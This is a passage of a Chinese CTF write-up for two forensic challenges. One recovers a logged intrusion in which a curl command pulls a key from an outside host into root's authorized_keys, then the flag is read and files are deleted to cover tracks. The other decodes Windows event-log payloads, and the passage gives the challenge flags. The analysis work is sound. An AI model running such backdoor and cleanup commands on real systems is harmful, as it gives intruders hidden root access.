20www-data:*:20206:0:99999:7:::
21backup:*:20206:0:99999:7:::
22list:*:20206:0:99999:7:::
23irc:*:20206:0:99999:7:::
24_apt:*:20206:0:99999:7:::
25nobody:*:20206:0:99999:7:::
26systemd-network:!*:20225::::::
27systemd-timesync:!*:20225::::::
28messagebus:!:20225::::::
29sshd:!:20225::::::
30
31curl http://knowledge-universal/authorization -o /root/.ssh/authorized_keys
32ls -laR /root
33/root:
34total 28
35drwx------ 1 root root 4096 May 17 15:12 .
36drwxr-xr-x 1 root root 4096 May 17 19:00 ..
37-rw-r--r-- 1 root root  571 Apr 10  2021 .bashrc
38-rw-r--r-- 1 root root  161 Jul  9  2019 .profile
39drwx------ 1 root root 4096 May 17 19:00 .ssh
40-rw-r--r-- 1 root root   50 May 17 15:12 flag.txt
41
42/root/.ssh:
43total 16
44drwx------ 1 root root 4096 May 17 19:00 .
45drwx------ 1 root root 4096 May 17 15:12 ..
46-rw-r--r-- 1 root root  105 May 17 19:00 authorized_keys
47
48md5sum /root/.ssh/authorized_keys
49306171d90074563d46750370e1b7704f  /root/.ssh/authorized_keys
50
51base64 /root/flag.txt
52UlVTRUN7a24wY2tfa24wY2tfeW91X2g0dmVfYV9wNGNrNGdlX2luX3RoM19tNDFsfQo=
53
54rm symbols.zip
55rm disk_cleanup
56exit
```

`UlVTRUN7a24wY2tfa24wY2tfeW91X2g0dmVfYV9wNGNrNGdlX2luX3RoM19tNDFsfQo=` 经过 base64 解码得到的就是 flag

### FLAG

flag

```
🚩RUSEC{kn0ck_kn0ck_you_h4ve_a_p4ck4ge_in_th3_m41l}
```

## :(

### Challenge

> As I look back at my RUSEC memories, I remembered the time that I met my mentor! Seems like he accidently kept sending my machine a payload that made my screen go blue…

### Solution

先把拿到的 evtx 日志转换为 xml 文件

python

```python
1import Evtx.Evtx as evtx
2
3input = "Challenge.evtx"
4output = "Challenge.xml"
5
6with open(output, 'w', encoding='utf-8') as f_out:
7    f_out.write('<?xml version="1.0" encoding="utf-8"?>\n')
8    f_out.write('<Events>\n')
9
10    with evtx.Evtx(input) as log:
11        count = 0
12        for record in log.records():
13            f_out.write(record.xml() + '\n')
14            count += 1
```

然后把输出的内容丢给 AI 一把梭了

1. **分析题目线索**：

   - 题目描述提到了“blue screen”（蓝屏）和“payload”（攻击载荷）。
   - 提供的文件是 XML 格式的 Windows 事件日志。
   - 在 Windows 日志中，蓝屏死机（BSOD）通常会生成 **BugCheck** 事件（Event ID 1001）。随后的重启过程会记录系统未正常关闭的事件（Event ID 41 和 6008）。
2. **定位关键日志条目**：

   - 在 XML 文件末尾，可以发现密集出现的以下三类事件，且它们包含 `<Binary>` 字段（存储了 Base64 编码的数据）：
     - **Event ID 1001 (BugCheck)**: 共 10 条记录。
     - **Event ID 41 (Kernel-Power)**: 共 10 条记录。
     - **Event ID 6008 (EventLog)**: 共 10 条记录。
   - 题目暗示 flag 隐藏在这些导致蓝屏的“payload”数据中。
3. **提取并解码数据**：

   - 这些 `<Binary>` 字段中的数据是 Base64 编码的。
   - 经过测试发现，这些数据采用了**双重 Base64 编码**。
   - 我们需要对这三组事件中的每一条进行双重解码，寻找有意义的字符串。

   **第一组：Event ID 1001 (BugCheck)**

   - 检查第 9 条记录（EventRecordID 45640）：
     - XML Binary: `VWxWVFJVTjdNM1JsY201aGJGOWliSFV6WHc9PQ==`
     - 第1次解码: `UlVTRUN7M3Rlcm5hbF9ibHUzXw==`
     - 第2次解码: `RUSEC{3ternal_blu3_`
   - 这显然是 flag 的开头部分。

   **第二组：Event ID 41 (Kernel-Power)**

   - 检查第 6 条记录（EventRecordID 45647）：
     - XML Binary: `YzBCa1gyWmhZek5mYzIxaWRnPT0=`
     - 第1次解码: `c0BkX2ZhYzNfc21idg==`
     - 第2次解码: `s@d_fac3_smbv`
   - 这就构成了中间部分。“s@d_fac3”对应题目名称 `:(`（Sad face/BSOD 笑脸），“smbv”对应导致蓝屏的永恒之蓝漏洞（涉及 SMB 协议）。

   **第三组：Event ID 6008 (Unexpected Shutdown)**

   - 检查第 4 条记录（EventRecordID 45655）：
     - XML Binary: `MV8zODkwY24yazI5fQ==`
     - 第1次解码（第1次解码结果已经是明文了，之前的 pattern 是双重，但这里直接解出了 ASCII 字符串，且格式符合）: `1_3890cn2k29}`
   - 这是 flag 的结尾部分，包含右花括号 `}`。
4. **拼接 flag**：

   - 按照事件发生的逻辑顺序（BugCheck崩溃 -> Kernel-Power重启检测 -> EventLog记录意外关闭）以及 flag 的语义（前缀、中间、后缀）进行拼接：
   - Part 1: `RUSEC{3ternal_blu3_`
   - Part 2: `s@d_fac3_smbv`
   - Part 3: `1_3890cn2k29}`
   - 组合后：`RUSEC{3ternal_blu3_s@d_fac3_smbv1_3890cn2k29}`
   - 语义验证：`smbv1` 正是永恒之蓝（EternalBlue）利用的漏洞协议版本，非常通顺。

### FLAG

flag

```
🚩RUSEC{3ternal_blu3_s@d_fac3_smbv1_3890cn2k29}
```
